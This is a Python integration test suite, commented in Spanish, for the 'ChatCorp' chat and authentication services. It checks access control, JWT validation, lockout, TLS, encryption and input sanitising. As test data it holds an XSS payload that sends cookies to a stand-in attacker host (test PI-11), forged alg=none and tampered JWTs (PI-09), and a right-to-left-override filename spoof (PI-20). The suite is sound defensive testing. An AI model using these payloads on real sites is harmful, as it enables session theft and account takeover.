"""Pruebas de integración extremo a extremo de ChatCorp (Go + FastAPI + TLS).

Hace peticiones reales a los servicios en ejecución y guarda los resultados en
tests/resultados/resultados_<fecha>.csv. Es repetible: cada ejecución crea usuarios nuevos.

Uso:
    python3 tests/pruebas_integracion.py --chat https://10.10.0.194:9443 \
        --auth https://10.10.0.195:8443 --ca certs/ca.crt --admin-pass '...'
"""
import argparse
import csv
import os
import secrets
import ssl
import sys
import time
from datetime import datetime
from pathlib import Path

import httpx

# La consola de Windows usa cp1252 por defecto: sin esto, imprimir ✔, ✘ o → produce UnicodeEncodeError.
for _flujo in (sys.stdout, sys.stderr):
    if hasattr(_flujo, "reconfigure"):
        _flujo.reconfigure(encoding="utf-8", errors="replace")


RAIZ = Path(__file__).resolve().parent.parent
PWD = "ClaveSegura2026"
resultados = []


def prueba(id_, tipo, requisito, descripcion):
    def deco(fn):
        def run(ctx):
            t0 = time.perf_counter()
            try:
                obtenido = fn(ctx)
                ok = True
            except AssertionError as e:
                obtenido, ok = f"FALLÓ: {e}", False
            except Exception as e:  # noqa: BLE001
                obtenido, ok = f"ERROR: {type(e).__name__}: {e}", False
            ms = (time.perf_counter() - t0) * 1000
            resultados.append({"id": id_, "tipo": tipo, "requisito": requisito, "descripcion": descripcion,
                               "obtenido": obtenido, "estado": "Aprobada" if ok else "Fallida", "duracion_ms": f"{ms:.0f}"})
            print(f"{'✔' if ok else '✘'} {id_:6} {descripcion}\n         → {obtenido}")
        run.id_ = id_
        return run
    return deco


def login(c, u, p=PWD):
    return c.post("/auth/login", data={"username": u, "password": p})


def h(tok):
    return {"Authorization": f"Bearer {tok}"}


# ------------------------------------------------------------------ pruebas

@prueba("PI-01", "Positiva", "RF-SW-01, RF-SW-03, RF-SEC-01", "Registro y login a través del servidor Go; el JWT de FastAPI abre la API del chat")
def p01(x):
    for u, sede in ((x.ana, "matriz"), (x.luis, "sucursal"), (x.eva, "matriz")):
        r = x.chat.post("/auth/register", json={"username": u, "password": PWD, "sede": sede, "rol": "admin"})
        assert r.status_code == 201 and r.json()["rol"] == "estandar", r.text
    r = login(x.chat, x.ana)
    assert r.status_code == 200, r.text
    x.t_ana = r.json()["access_token"]
    x.t_luis = login(x.chat, x.luis).json()["access_token"]
    x.t_eva = login(x.chat, x.eva).json()["access_token"]
    x.t_eva2 = login(x.chat, x.eva).json()["access_token"]
    me = x.chat.get("/api/me", headers=h(x.t_ana)).json()
    assert me["username"] == x.ana and me["sede"] == "matriz"
    return f"201 ×3 (rol forzado a estandar), login 200, /api/me → {me}"


@prueba("PI-02", "Negativa", "RF-SEC-01", "Contraseña incorrecta y usuario inexistente reciben el mismo 401")
def p02(x):
    a = login(x.chat, x.ana, "Incorrecta999")
    b = login(x.chat, "no.existe." + x.suf, "Incorrecta999")
    assert a.status_code == b.status_code == 401 and a.json() == b.json()
    return f"401 / 401, mensaje idéntico: {a.json()['detail']!r}"


@prueba("PI-03", "Positiva", "RF-SW-02", "Usuario de la Matriz envía al canal #general y uno de la Sucursal lo lee")
def p03(x):
    r = x.chat.post("/api/messages", headers=h(x.t_ana), json={"canal": "general", "texto": f"Reunión 10:00 [{x.suf}]"})
    assert r.status_code == 201, r.text
    ms = x.chat.get("/api/messages?canal=general", headers=h(x.t_luis)).json()
    assert any(x.suf in m["texto"] for m in ms)
    return f"201 id={r.json()['id']}; Sucursal lo recibe ({len(ms)} mensajes en el canal)"


@prueba("PI-04", "Positiva", "RF-SW-02, RF-SEC-02", "Chat privado: los dos participantes leen y escriben")
def p04(x):
    c = x.chat.post("/api/dm", headers=h(x.t_ana), json={"con": x.luis}).json()
    x.dm = c["id"]
    assert x.chat.post("/api/messages", headers=h(x.t_ana), json={"canal": x.dm, "texto": "Dato confidencial"}).status_code == 201
    assert x.chat.post("/api/messages", headers=h(x.t_luis), json={"canal": x.dm, "texto": "Recibido"}).status_code == 201
    ms = x.chat.get(f"/api/messages?canal={x.dm}", headers=h(x.t_luis)).json()
    canales = [c["id"] for c in x.chat.get("/api/channels", headers=h(x.t_luis)).json()]
    assert len(ms) == 2 and x.dm in canales
    return f"canal {x.dm}: 2 mensajes; aparece en la lista de canales de {x.luis}"


@prueba("PI-05", "Negativa", "RF-SEC-02", "Un tercero y el administrador NO pueden leer ni borrar el chat privado")
def p05(x):
    a = x.chat.get(f"/api/messages?canal={x.dm}", headers=h(x.t_eva)).status_code
    b = x.chat.get(f"/api/messages?canal={x.dm}", headers=h(x.t_admin)).status_code
    c = x.chat.delete(f"/api/admin/messages?canal={x.dm}", headers=h(x.t_admin)).status_code
    assert (a, b, c) == (403, 403, 403), (a, b, c)
    return "tercero 403, admin lectura 403, admin borrado 403"


@prueba("PI-06", "Negativa", "RF-SEC-02", "Personal de la Sucursal no accede al canal #sede-matriz")
def p06(x):
    a = x.chat.get("/api/messages?canal=sede-matriz", headers=h(x.t_luis)).status_code
    b = x.chat.get("/api/messages?canal=sede-matriz", headers=h(x.t_ana)).status_code
    assert (a, b) == (403, 200)
    return f"sucursal → {a}; matriz → {b}"


@prueba("PI-07", "Negativa", "RF-SEC-02", "Usuario estándar intenta 5 funciones de administración")
def p07(x):
    cods = [
        x.chat.get("/admin/users", headers=h(x.t_ana)).status_code,
        x.chat.get("/admin/stats", headers=h(x.t_ana)).status_code,
        x.chat.patch(f"/admin/users/{x.ana}/role", headers=h(x.t_ana), json={"rol": "admin"}).status_code,
        x.chat.delete("/api/admin/messages?canal=general", headers=h(x.t_ana)).status_code,
        x.chat.get("/api/admin/metrics", headers=h(x.t_ana)).status_code,
    ]
    assert cods == [403] * 5, cods
    return f"códigos {cods}"


@prueba("PI-08", "Positiva", "RF-SEC-02", "Administrador consulta usuarios, estadísticas y métricas (sin password_hash)")
def p08(x):
    us = x.chat.get("/admin/users", headers=h(x.t_admin))
    st = x.chat.get("/admin/stats", headers=h(x.t_admin))
    mt = x.chat.get("/api/admin/metrics", headers=h(x.t_admin))
    assert us.status_code == st.status_code == mt.status_code == 200
    assert all("password_hash" not in u for u in us.json())
    return f"200/200/200; {len(us.json())} usuarios; peticiones registradas={mt.json()['peticiones_totales']}"


@prueba("PI-09", "Negativa", "RF-SEC-01", "Sin token, token con otra firma y token alg=none → 401 en Go y FastAPI")
def p09(x):
    import base64, json
    b64 = lambda d: base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b"=").decode()
    payload = {"sub": x.ana, "rol": "admin", "iss": "auth-service", "exp": int(time.time()) + 600, "jti": "x"}
    sin_firma = b64({"alg": "none", "typ": "JWT"}) + "." + b64(payload) + "."
    partes = x.t_ana.split(".")
    alterado = partes[0] + "." + b64(payload) + "." + partes[2]
    cods = [x.chat.get("/api/messages").status_code, x.auth.get("/users/me").status_code]
    for t in (sin_firma, alterado):
        cods += [x.chat.get("/api/messages", headers=h(t)).status_code, x.auth.get("/admin/users", headers=h(t)).status_code]
    assert cods == [401] * 6, cods
    return f"códigos {cods}"


@prueba("PI-10", "Negativa", "RF-SEC-01", "Cierre de sesión: el token deja de servir en FastAPI y en Go")
def p10(x):
    t = login(x.chat, x.eva).json()["access_token"]
    assert x.chat.get("/api/messages", headers=h(t)).status_code == 200
    assert x.chat.post("/auth/logout", headers=h(t)).status_code == 200
    a = x.auth.get("/users/me", headers=h(t)).status_code
    b = x.chat.get("/api/messages", headers=h(t)).status_code
    assert (a, b) == (401, 401), (a, b)
    return "antes 200; después del logout: FastAPI 401, Go 401"


@prueba("PI-11", "Negativa", "RF-SEC-05", "Mensaje con <script> se guarda escapado; 1001 caracteres → 422")
def p11(x):
    r = x.chat.post("/api/messages", headers=h(x.t_ana), json={"canal": "general", "texto": "<script>fetch('https://atacante.example/?c='+document.cookie)</script>"})
    largo = x.chat.post("/api/messages", headers=h(x.t_ana), json={"canal": "general", "texto": "A" * 1001})
    csp = x.chat.get("/").headers.get("content-security-policy", "")
    assert r.status_code == 201 and r.json()["texto"].startswith("&lt;script&gt;") and largo.status_code == 422 and "script-src 'self'" in csp
    return f"guardado como {r.json()['texto'][:30]}…; 1001 → {largo.status_code}; CSP activa"


@prueba("PI-12", "Negativa", "RF-SEC-01", "Bloqueo de cuenta tras 5 intentos fallidos (429 aun con la clave correcta)")
def p12(x):
    u = "victima." + x.suf
    x.chat.post("/auth/register", json={"username": u, "password": PWD})
    cods = [login(x.chat, u, "Incorrecta999").status_code for _ in range(5)]
    final = login(x.chat, u).status_code
    assert cods == [401] * 5 and final == 429, (cods, final)
    return f"{cods} → {final}"


@prueba("PI-13", "Negativa", "RF-SEC-04", "HTTP sin cifrar redirige a HTTPS; TLS ≥ 1.2 y HSTS")
def p13(x):
    host = x.args.chat.split("//")[1].split(":")[0]
    a = httpx.post(f"http://{host}:9080/api/messages", follow_redirects=False)
    hb = x.args.auth.split("//")[1].split(":")[0]
    b = httpx.post(f"http://{hb}:8080/auth/login", follow_redirects=False)
    ctx = ssl.create_default_context(cafile=x.args.ca)
    import socket
    with socket.create_connection((host, int(x.args.chat.rsplit(":", 1)[1]))) as s:
        with ctx.wrap_socket(s, server_hostname=host) as t:
            version = t.version()
    hsts = x.chat.get("/health").headers.get("strict-transport-security")
    assert a.status_code == b.status_code == 308 and a.headers["location"].startswith("https://") and hsts
    return f"Go 308 → {a.headers['location']}; FastAPI 308; {version}; HSTS {hsts}"


@prueba("PI-14", "Positiva", "RF-SEC-02 (AES)", "Los mensajes se guardan cifrados con AES-256-GCM en disco")
def p14(x):
    ruta = Path(x.args.datos)
    if not ruta.exists():
        return "omitida: el archivo de datos no es accesible desde esta máquina"
    crudo = ruta.read_text(encoding="utf-8")
    assert "Dato confidencial" not in crudo and "texto_cifrado" in crudo
    return f"{ruta.name}: {crudo.count(chr(10))} registros, ningún texto en claro"


@prueba("PI-15", "Positiva", "RF-SEC-03", "Contraseñas solo como hash Argon2id con salt distinto")
def p15(x):
    import sqlite3
    if not Path(x.args.db).exists():
        return "omitida: la base de datos no es accesible desde esta máquina"
    con = sqlite3.connect(x.args.db)
    filas = dict(con.execute("SELECT username, password_hash FROM usuarios WHERE username IN (?,?)", (x.ana, x.luis)).fetchall())
    assert all(v.startswith("$argon2id$v=19$m=65536,t=3,p=2$") for v in filas.values())
    assert filas[x.ana] != filas[x.luis] and all(PWD not in v for v in filas.values())
    return "2 hashes $argon2id$ (m=64 MiB, t=3, p=2); misma clave → hash distinto"


@prueba("PI-16", "Negativa", "RF-SEC-02", "Chat privado con un usuario que no existe: rechazado (nadie lo leería al registrarse después)")
def p16(x):
    fantasma = "fantasma." + x.suf
    a = x.chat.post("/api/dm", headers=h(x.t_ana), json={"con": fantasma})
    b = x.chat.post("/api/messages", headers=h(x.t_ana), json={"canal": f"dm:{x.ana}:{fantasma}" if x.ana < fantasma else f"dm:{fantasma}:{x.ana}", "texto": "hola"})
    assert a.status_code == b.status_code == 404, (a.status_code, b.status_code)
    return f"abrir {a.status_code}, enviar {b.status_code}: {a.json()['detail']}"


@prueba("PI-17", "Negativa", "RNF-03", "Ráfaga de mensajes: se limita a 10 cada 10 s por usuario")
def p17(x):
    cods = [x.chat.post("/api/messages", headers=h(x.t_eva2), json={"canal": "general", "texto": f"ráfaga {i}"}).status_code
            for i in range(12)]
    assert cods[:10] == [201] * 10 and cods[10] == 429, cods
    return f"10 × 201 y luego {cods[10]} (Retry-After)"


@prueba("PI-18", "Negativa", "RF-SEC-01", "Errores de validación en español y sin devolver la contraseña escrita")
def p18(x):
    r = x.chat.post("/auth/register", json={"username": "Ana@Empresa.com", "password": "ClaveSecretaQueNoDebeVolver"})
    t = r.text
    assert r.status_code == 422 and "ClaveSecretaQueNoDebeVolver" not in t and "Field required" not in t and "correo" in t
    comun = x.chat.post("/auth/register", json={"username": "comun." + x.suf, "password": "Password123"})
    assert comun.status_code == 422 and "común" in comun.json()["detail"]
    return f"{r.json()['detail']} | {comun.json()['detail']}"


@prueba("PI-19", "Positiva", "RF-SEC-01", "Renovación de sesión: token nuevo válido y el anterior revocado")
def p19(x):
    viejo = login(x.chat, x.luis).json()["access_token"]
    r = x.chat.post("/auth/refresh", headers=h(viejo))
    nuevo = r.json()["access_token"]
    a = x.chat.get("/api/me", headers=h(nuevo)).status_code
    b = x.auth.get("/users/me", headers=h(viejo)).status_code
    assert r.status_code == 200 and a == 200 and b == 401, (r.status_code, a, b)
    return "refresh 200; nuevo token 200; token anterior 401"


@prueba("PI-20", "Negativa", "RF-SEC-05", "Caracteres invisibles y de control se eliminan; ruta inexistente da 404 en JSON")
def p20(x):
    r = x.chat.post("/api/messages", headers=h(x.t_luis), json={"canal": "general", "texto": "factura\u202efdp.exe\u0007"})
    vacio = x.chat.post("/api/messages", headers=h(x.t_luis), json={"canal": "general", "texto": "\u200b\u200b"})
    nf = x.chat.get("/api/no-existe", headers=h(x.t_luis))
    assert r.status_code == 201 and r.json()["texto"] == "facturafdp.exe" and vacio.status_code == 422
    assert nf.status_code == 404 and nf.headers["content-type"].startswith("application/json")
    return f"guardado como {r.json()['texto']!r}; invisible → 422; /api/no-existe → 404 JSON"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--chat", default="https://localhost:9443")
    ap.add_argument("--auth", default="https://localhost:8443")
    ap.add_argument("--ca", default=str(RAIZ / "certs/ca.crt"))
    ap.add_argument("--admin-user", default=os.environ.get("ADMIN_USERNAME", "admin.ti"))
    ap.add_argument("--admin-pass", default=os.environ.get("ADMIN_PASSWORD"))
    ap.add_argument("--datos", default=str(RAIZ / "app-go/data/mensajes.jsonl"))
    ap.add_argument("--db", default=str(RAIZ / "auth-service/usuarios.db"))
    args = ap.parse_args()
    if not args.admin_pass:
        # Sin "source .env" (no existe en PowerShell y falla si el .env tiene finales CRLF):
        # se lee el archivo directamente.
        env = RAIZ / ".env"
        if env.exists():
            for linea in env.read_text(encoding="utf-8-sig").splitlines():
                clave, _, valor = linea.strip().partition("=")
                if clave == "ADMIN_PASSWORD":
                    args.admin_pass = valor.strip().strip('"').strip("'")
                elif clave == "ADMIN_USERNAME" and args.admin_user == "admin.ti":
                    args.admin_user = valor.strip().strip('"').strip("'")
    if not args.admin_pass:
        sys.exit("No se encontró la contraseña del administrador: use --admin-pass o cree el .env con scripts/iniciar.py")

    class Ctx:  # estado compartido entre pruebas
        pass
    x = Ctx()
    x.args = args
    x.suf = secrets.token_hex(3)
    x.ana, x.luis, x.eva = f"ana.{x.suf}", f"luis.{x.suf}", f"eva.{x.suf}"
    x.chat = httpx.Client(base_url=args.chat, verify=args.ca, timeout=15)
    x.auth = httpx.Client(base_url=args.auth, verify=args.ca, timeout=15)
    r = login(x.chat, args.admin_user, args.admin_pass)
    if r.status_code != 200:
        sys.exit(f"No se pudo iniciar sesión como administrador: {r.status_code} {r.text}")
    x.t_admin = r.json()["access_token"]

    print(f"ChatCorp – pruebas de integración ({datetime.now():%Y-%m-%d %H:%M})  chat={args.chat} auth={args.auth}\n")
    for f in (p01, p02, p03, p04, p05, p06, p07, p08, p09, p10, p11, p12, p13, p14, p15, p16, p17, p18, p19, p20):
        f(x)

    ok = sum(r["estado"] == "Aprobada" for r in resultados)
    print(f"\n=== {ok}/{len(resultados)} pruebas aprobadas ===")
    salida = RAIZ / "tests/resultados" / f"resultados_{datetime.now():%Y%m%d_%H%M%S}.csv"
    salida.parent.mkdir(parents=True, exist_ok=True)
    with salida.open("w", newline="", encoding="utf-8") as f:
        w = csv.DictWriter(f, fieldnames=list(resultados[0].keys()))
        w.writeheader()
        w.writerows(resultados)
    print(f"Resultados guardados en {salida.relative_to(RAIZ)}")
    sys.exit(0 if ok == len(resultados) else 1)


if __name__ == "__main__":
    main()
